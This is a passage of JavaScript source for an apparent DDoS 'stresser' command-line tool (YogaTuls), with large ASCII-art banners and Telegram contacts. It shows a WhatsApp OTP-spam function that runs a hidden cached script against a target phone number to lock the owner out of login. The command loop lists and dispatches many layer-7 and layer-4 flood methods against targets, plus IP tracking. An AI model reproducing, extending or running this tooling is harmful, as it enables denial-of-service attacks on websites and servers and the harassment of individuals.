║⣿⣿⣿⣿⠇         ⢀⣠⣤⣶⣿⣿⠏     ⠘⣿⣿⣿:⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿        ⣠⣴⣿⣿⣿⣿⣿⣥⣷⠇    .⢹⣿⣿⣿⣿⣿⣿:║   ║        • Admin [ True ] ✅
║⣿⣿⣿⡇    ⢀⣠⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⡏    ....⢸.⣿⣿⣿⣿⣿║   ║        • Premium [ True ] ✅
║⣿⣿⣿⣿     ⣹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇     ....⣸⣿⣿⣿⣿⣿║   ║        • Basic [ True ] ✅
║⣿⣿⣿⣿⡆  ⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠉    .⢠..⣿⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿⣿⣄⣠⣽⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿....   .⢠.⣿⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡍ ⢀.⣴⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Developer telegram : @YogaUnflyty
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Team name : Marga SuperLases
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Group team : https://t.me/msllovie
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  PowerProff : https://t.me/mslchanell
╚══════════════════════════════╩══╩════════════════════════════════════════╝
                    OTP Killer Has Been Launched
========================================================================
Target   : ${target}
Duration : ${duration}
Dev Telegram : @YogaUnflyty

Spamming WhatsApp OTP That Can Annoy Someone Or Maybe Make Them Cannot Login`)
} catch (error) {
  console.log(`Oops Something Went Wrong`)
}

const metode = path.join(__dirname, `/lib/cache/StarsXTemp`);
exec(`node ${metode} +${target} ${duration}`)
sigma()
};
// [========================================] //
async function subdomen(args) {
  if (args.length < 1) {
    console.log(`Example: .subdo-finder domain
.subdo-finder starsx.tech`);
    sigma();
	return
  }
const [domain] = args
try {
let response = await axios.get(`https://api.agatz.xyz/api/subdomain?url=${domain}`);
let hasilmanuk = response.data.data.map((data, index) => {
return `${data}`;
}).join('\n');
console.log(`

$$$$$$$\                                            $$\                               
$$  __$$\                                           $$ |                              
$$ |  $$ | $$$$$$\  $$\   $$\  $$$$$$$\ $$\   $$\ $$$$$$\    $$$$$$\        $$\   $$\ 
$$ |  $$ |$$  __$$\ \$$\ $$  |$$  _____|$$ |  $$ |\_$$  _|  $$  __$$\       \$$\ $$  |
$$ |  $$ |$$$$$$$$ | \$$$$  / $$ /      $$ |  $$ |  $$ |    $$$$$$$$ |       \$$$$  / 
$$ |  $$ |$$   ____| $$  $$<  $$ |      $$ |  $$ |  $$ |$$\ $$   ____|       $$  $$<  
$$$$$$$  |\$$$$$$$\ $$  /\$$\ \$$$$$$$\ \$$$$$$  |  \$$$$  |\$$$$$$$\       $$  /\$$\ 
\_______/  \_______|\__/  \__| \_______| \______/    \____/  \_______|      \__/  \__|
                                                                                      

╔══════════════════════════════╦════════════════════════════════════════════╗  
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║           
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║         ── 𖥔  YogaTuls ${version}
║⣿⣿⣿⣿⣿⣿⣿⣿⡿⠛⠉⠁       ⠉⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   
║⣿⣿⣿⣿⣿⣿⡟⠉               ⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿║    🚀 DDOS PLAN : ADMIN 🔵@YogaUnflyty          
║⣿⣿⣿⣿⣿⠋            ⢀⣤⣦    ⠘.⣿⣿⣿⣿⣿⣿⣿⣿⣿╠══╦════════════════════════════════════════╣
║⣿⣿⣿⣿⠇         ⢀⣠⣤⣶⣿⣿⠏     ⠘⣿⣿⣿:⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿        ⣠⣴⣿⣿⣿⣿⣿⣥⣷⠇    .⢹⣿⣿⣿⣿⣿⣿:║   ║        • Admin [ True ] ✅
║⣿⣿⣿⡇    ⢀⣠⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⡏    ....⢸.⣿⣿⣿⣿⣿║   ║        • Premium [ True ] ✅
║⣿⣿⣿⣿     ⣹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇     ....⣸⣿⣿⣿⣿⣿║   ║        • Basic [ True ] ✅
║⣿⣿⣿⣿⡆  ⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠉    .⢠..⣿⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿⣿⣄⣠⣽⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿....   .⢠.⣿⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡍ ⢀.⣴⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Developer telegram : @YogaUnflyty
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Team name : Marga SuperLases
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Group team : https://t.me/msllovie
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  PowerProff : https://t.me/mslchanell
╚══════════════════════════════╩══╩════════════════════════════════════════╝
                        Subdomains Finder
========================================================================
${hasilmanuk}`)
} catch (error) {
  console.log(`Oops Something Went Wrong`)
  sigma()
}
sigma()
};
// [========================================] //
async function chat_ai() {
permen.question('[\x1b[1m\x1b[31mxroot@Xtrip Stresser:~/Yog4# \x1b[0m]: \n', async (yakin) => {
if (yakin === 'exit') {
  console.log(`Chat Ai Has Ended`)
  sigma()
} else {
  try {
let skidie = await axios.get(`https://api.agatz.xyz/api/ragbot?message=${yakin}`)
let kiddies = await skidie.data
console.log(`
[ Ragbot ]:
${kiddies.data}
`)
  } catch (error) {
      console.log(error)
  }
  chat_ai()
}})
}
// [========================================] //
async function sigma() {
const getNews = await fetch(`https://raw.githubusercontent.com/Yogazyy/cache/main/news.txt`)
const latestNews = await getNews.text();
const creatorCredits = `
$$$$$$$\                                            $$\                               
$$  __$$\                                           $$ |                              
$$ |  $$ | $$$$$$\  $$\   $$\  $$$$$$$\ $$\   $$\ $$$$$$\    $$$$$$\        $$\   $$\ 
$$ |  $$ |$$  __$$\ \$$\ $$  |$$  _____|$$ |  $$ |\_$$  _|  $$  __$$\       \$$\ $$  |
$$ |  $$ |$$$$$$$$ | \$$$$  / $$ /      $$ |  $$ |  $$ |    $$$$$$$$ |       \$$$$  / 
$$ |  $$ |$$   ____| $$  $$<  $$ |      $$ |  $$ |  $$ |$$\ $$   ____|       $$  $$<  
$$$$$$$  |\$$$$$$$\ $$  /\$$\ \$$$$$$$\ \$$$$$$  |  \$$$$  |\$$$$$$$\       $$  /\$$\ 
\_______/  \_______|\__/  \__| \_______| \______/    \____/  \_______|      \__/  \__|
                                                                                      

╔══════════════════════════════╦════════════════════════════════════════════╗  
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║           
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║         ── 𖥔  YogaTuls ${version}
║⣿⣿⣿⣿⣿⣿⣿⣿⡿⠛⠉⠁       ⠉⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   
║⣿⣿⣿⣿⣿⣿⡟⠉               ⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿║    🚀 DDOS PLAN : ADMIN 🔵@YogaUnflyty          
║⣿⣿⣿⣿⣿⠋            ⢀⣤⣦    ⠘.⣿⣿⣿⣿⣿⣿⣿⣿⣿╠══╦════════════════════════════════════════╣
║⣿⣿⣿⣿⠇         ⢀⣠⣤⣶⣿⣿⠏     ⠘⣿⣿⣿:⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿        ⣠⣴⣿⣿⣿⣿⣿⣥⣷⠇    .⢹⣿⣿⣿⣿⣿⣿:║   ║        • Admin [ True ] ✅
║⣿⣿⣿⡇    ⢀⣠⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⡏    ....⢸.⣿⣿⣿⣿⣿║   ║        • Premium [ True ] ✅
║⣿⣿⣿⣿     ⣹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇     ....⣸⣿⣿⣿⣿⣿║   ║        • Basic [ True ] ✅
║⣿⣿⣿⣿⡆  ⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠉    .⢠..⣿⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿⣿⣄⣠⣽⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿....   .⢠.⣿⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡍ ⢀.⣴⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Developer telegram : @YogaUnflyty
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Team name : Marga SuperLases
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Group team : https://t.me/msllovie
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  PowerProff : https://t.me/mslchanell
╚══════════════════════════════╩══╩════════════════════════════════════════╝
THANK ALL DEVELOPER AND YOGA LUP LUP

Thx To:
ChatGPT ( Fixing Error )
Yogaxxy ( Developer )
Member And User ( Ga Buat Yang Dapet Gratis )
My Family
PLN Dan Wifi
Github
YouTube ( Music )
Allah SWT
`
permen.question('[\x1b[1m\x1b[32mroot@Xtrip Stresser:~/Yog4# \x1b[0m]: \n', (input) => {
  const [command, ...args] = input.trim().split(/\s+/);

  if (command === 'help') {
    console.log(`
    $$$$$$$\                                            $$\                               
$$  __$$\                                           $$ |                              
$$ |  $$ | $$$$$$\  $$\   $$\  $$$$$$$\ $$\   $$\ $$$$$$\    $$$$$$\        $$\   $$\ 
$$ |  $$ |$$  __$$\ \$$\ $$  |$$  _____|$$ |  $$ |\_$$  _|  $$  __$$\       \$$\ $$  |
$$ |  $$ |$$$$$$$$ | \$$$$  / $$ /      $$ |  $$ |  $$ |    $$$$$$$$ |       \$$$$  / 
$$ |  $$ |$$   ____| $$  $$<  $$ |      $$ |  $$ |  $$ |$$\ $$   ____|       $$  $$<  
$$$$$$$  |\$$$$$$$\ $$  /\$$\ \$$$$$$$\ \$$$$$$  |  \$$$$  |\$$$$$$$\       $$  /\$$\ 
\_______/  \_______|\__/  \__| \_______| \______/    \____/  \_______|      \__/  \__|
                                                                                      

╔══════════════════════════════╦════════════════════════════════════════════╗  
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║           
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║         ── 𖥔  YogaTuls ${version}
║⣿⣿⣿⣿⣿⣿⣿⣿⡿⠛⠉⠁       ⠉⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   
║⣿⣿⣿⣿⣿⣿⡟⠉               ⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿║    🚀 DDOS PLAN : ADMIN 🔵@YogaUnflyty          
║⣿⣿⣿⣿⣿⠋            ⢀⣤⣦    ⠘.⣿⣿⣿⣿⣿⣿⣿⣿⣿╠══╦════════════════════════════════════════╣
║⣿⣿⣿⣿⠇         ⢀⣠⣤⣶⣿⣿⠏     ⠘⣿⣿⣿:⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿        ⣠⣴⣿⣿⣿⣿⣿⣥⣷⠇    .⢹⣿⣿⣿⣿⣿⣿:║   ║        • Admin [ True ] ✅
║⣿⣿⣿⡇    ⢀⣠⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⡏    ....⢸.⣿⣿⣿⣿⣿║   ║        • Premium [ True ] ✅
║⣿⣿⣿⣿     ⣹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇     ....⣸⣿⣿⣿⣿⣿║   ║        • Basic [ True ] ✅
║⣿⣿⣿⣿⡆  ⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠉    .⢠..⣿⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿⣿⣄⣠⣽⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿....   .⢠.⣿⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡍ ⢀.⣴⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Developer telegram : @YogaUnflyty
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Team name : Marga SuperLases
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Group team : https://t.me/msllovie
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  PowerProff : https://t.me/mslchanell
╚══════════════════════════════╩══╩════════════════════════════════════════╝
    [==============WELCOME TO TOOLS ATTACK===================]
|| l7methods      || METHODS L7
|| l4methods      || METHODS L4
|| track-ip     || LACAK IP
|| subdo-finder || MELIHAT DOMAIN - SUBDO
|| kill-wifi    || COMMING SOON
|| kill-otp.    || SPAM OTP WA / PAIRING
|| kill-ping    || COMMING SOON
|| attackl7     || ATTACK WEB L7
|| attackl4     || ATTACK L4
|| ongoing      || ONGOING ATTACK
|| news         || INFO NEW
|| ai     || CHAT AI GPT
|| credits      || CREDIT FOR DEVELOPER
|| clear        || CLEAR TERMINAL
[===============THANKS=================]
`);
sigma();
  } else if (command === 'l4methods') {
    console.log(`
    
$$$$$$$\                                            $$\                               
$$  __$$\                                           $$ |                              
$$ |  $$ | $$$$$$\  $$\   $$\  $$$$$$$\ $$\   $$\ $$$$$$\    $$$$$$\        $$\   $$\ 
$$ |  $$ |$$  __$$\ \$$\ $$  |$$  _____|$$ |  $$ |\_$$  _|  $$  __$$\       \$$\ $$  |
$$ |  $$ |$$$$$$$$ | \$$$$  / $$ /      $$ |  $$ |  $$ |    $$$$$$$$ |       \$$$$  / 
$$ |  $$ |$$   ____| $$  $$<  $$ |      $$ |  $$ |  $$ |$$\ $$   ____|       $$  $$<  
$$$$$$$  |\$$$$$$$\ $$  /\$$\ \$$$$$$$\ \$$$$$$  |  \$$$$  |\$$$$$$$\       $$  /\$$\ 
\_______/  \_______|\__/  \__| \_______| \______/    \____/  \_______|      \__/  \__|
                                                                                      

╔══════════════════════════════╦════════════════════════════════════════════╗  
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║           
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║         ── 𖥔  YogaTuls ${version}
║⣿⣿⣿⣿⣿⣿⣿⣿⡿⠛⠉⠁       ⠉⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   
║⣿⣿⣿⣿⣿⣿⡟⠉               ⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿║    🚀 DDOS PLAN : ADMIN 🔵@YogaUnflyty          
║⣿⣿⣿⣿⣿⠋            ⢀⣤⣦    ⠘.⣿⣿⣿⣿⣿⣿⣿⣿⣿╠══╦════════════════════════════════════════╣
║⣿⣿⣿⣿⠇         ⢀⣠⣤⣶⣿⣿⠏     ⠘⣿⣿⣿:⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿        ⣠⣴⣿⣿⣿⣿⣿⣥⣷⠇    .⢹⣿⣿⣿⣿⣿⣿:║   ║        • Admin [ True ] ✅
║⣿⣿⣿⡇    ⢀⣠⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⡏    ....⢸.⣿⣿⣿⣿⣿║   ║        • Premium [ True ] ✅
║⣿⣿⣿⣿     ⣹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇     ....⣸⣿⣿⣿⣿⣿║   ║        • Basic [ True ] ✅
║⣿⣿⣿⣿⡆  ⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠉    .⢠..⣿⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿⣿⣄⣠⣽⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿....   .⢠.⣿⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡍ ⢀.⣴⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Developer telegram : @YogaUnflyty
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Team name : Marga SuperLases
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Group team : https://t.me/msllovie
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  PowerProff : https://t.me/mslchanell
╚══════════════════════════════╩══╩════════════════════════════════════════╝

[==================ATTACK L4 METHODS=======================]
|| udp-raw || VVIP
|| kill-ssh || VVIP
|| kill-do || VVIP
|| samp || VIP
|| mc-flood || VVIP
[===================THANKS======================]
`);
    sigma();
  } else if (command === 'l7methods') {
    console.log(` 
    
$$$$$$$\                                            $$\                               
$$  __$$\                                           $$ |                              
$$ |  $$ | $$$$$$\  $$\   $$\  $$$$$$$\ $$\   $$\ $$$$$$\    $$$$$$\        $$\   $$\ 
$$ |  $$ |$$  __$$\ \$$\ $$  |$$  _____|$$ |  $$ |\_$$  _|  $$  __$$\       \$$\ $$  |
$$ |  $$ |$$$$$$$$ | \$$$$  / $$ /      $$ |  $$ |  $$ |    $$$$$$$$ |       \$$$$  / 
$$ |  $$ |$$   ____| $$  $$<  $$ |      $$ |  $$ |  $$ |$$\ $$   ____|       $$  $$<  
$$$$$$$  |\$$$$$$$\ $$  /\$$\ \$$$$$$$\ \$$$$$$  |  \$$$$  |\$$$$$$$\       $$  /\$$\ 
\_______/  \_______|\__/  \__| \_______| \______/    \____/  \_______|      \__/  \__|
                                                                                      

╔══════════════════════════════╦════════════════════════════════════════════╗  
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║           
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║         ── 𖥔  YogaTuls ${version}
║⣿⣿⣿⣿⣿⣿⣿⣿⡿⠛⠉⠁       ⠉⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   
║⣿⣿⣿⣿⣿⣿⡟⠉               ⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿║    🚀 DDOS PLAN : ADMIN 🔵@YogaUnflyty          
║⣿⣿⣿⣿⣿⠋            ⢀⣤⣦    ⠘.⣿⣿⣿⣿⣿⣿⣿⣿⣿╠══╦════════════════════════════════════════╣
║⣿⣿⣿⣿⠇         ⢀⣠⣤⣶⣿⣿⠏     ⠘⣿⣿⣿:⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿        ⣠⣴⣿⣿⣿⣿⣿⣥⣷⠇    .⢹⣿⣿⣿⣿⣿⣿:║   ║        • Admin [ True ] ✅
║⣿⣿⣿⡇    ⢀⣠⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⡏    ....⢸.⣿⣿⣿⣿⣿║   ║        • Premium [ True ] ✅
║⣿⣿⣿⣿     ⣹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇     ....⣸⣿⣿⣿⣿⣿║   ║        • Basic [ True ] ✅
║⣿⣿⣿⣿⡆  ⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠉    .⢠..⣿⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿⣿⣄⣠⣽⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿....   .⢠.⣿⣿⣿⣿⣿║   ║
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡍ ⢀.⣴⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Developer telegram : @YogaUnflyty
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Team name : Marga SuperLases
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  Group team : https://t.me/msllovie
║⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿║   ║ ── 𖥔  PowerProff : https://t.me/mslchanell
╚══════════════════════════════╩══╩════════════════════════════════════════╝

[==================ATTACK L7 METHODS=======================]
|| flood      || LAYER 7 
|| tls        || LAYER 7
|| strike     || LAYER 7 
|| kill       || LAYER 7
|| raw        || LAYER 7 
|| bypass     || LAYER 7 
|| thunder    || LAYER 7
|| storm      || LAYER 7
|| rape       || LAYER 7
|| destroy    || LAYER 7
|| slim       || LAYER 7
|| skynet-tls || LAYER 7
|| glory      || LAYER 7
|| mixsyn     || LAYER 7
|| mix        || LAYER 7 
|| vxx        || LAYER 7
|| geckold    || LAYER 7
|| lezkill     || LAYER 7
|| tls-vip     || LAYER 7
|| httpddos  || NEW
|| https-rapid || NEW 
|| httpx      || NEW
|| hyper      || NEW
|| medusa    || NEW 
|| poseidon   || NEW 
[===================THANKS======================]
`);
    sigma();
  } else if (command === 'news') {
    console.log(`
${latestNews}`);
    sigma();
  } else if (command === 'credits') {
    console.log(`
${creatorCredits}`);
    sigma();
  } else if (command === 'attackl7') {
    handleAttackl7Command(args);
  } else if (command === 'attackl4') {
    handleAttackl4Command(args);
  } else if (command === 'kill-otp') {
    killOTP(args);
  } else if (command === 'ongoing') {
    ongoingAttack()
    sigma()
  } else if (command === 'track-ip') {
    trackIP(args);
  } else if (command === 'ai') {
    console.log(`Yogaxxy Ai Ragbot Started
Type "exit" To Stop Chat`);
    chat_ai()
  } else if (command === 'kill-ping') {
    pod(args)
  } else if (command === 'subdo-finder') {
    subdomen(args)
  } else if (command === 'kill-wifi') {
    killWifi()
  } else if (command === 'clear') {
    banner()
    sigma()
    } else {
    console.log(`${command} Not Found`);
    sigma();
  }
});
}
// [========================================] //
function clearall() {
  clearProxy()
  clearUserAgent()
}
// [========================================] //
process.on('exit', clearall);
process.on('SIGINT', () => {
  clearall()
  process.exit();
});
process.on('SIGTERM', () => {
clearall()
 process.exit();
});

bootup()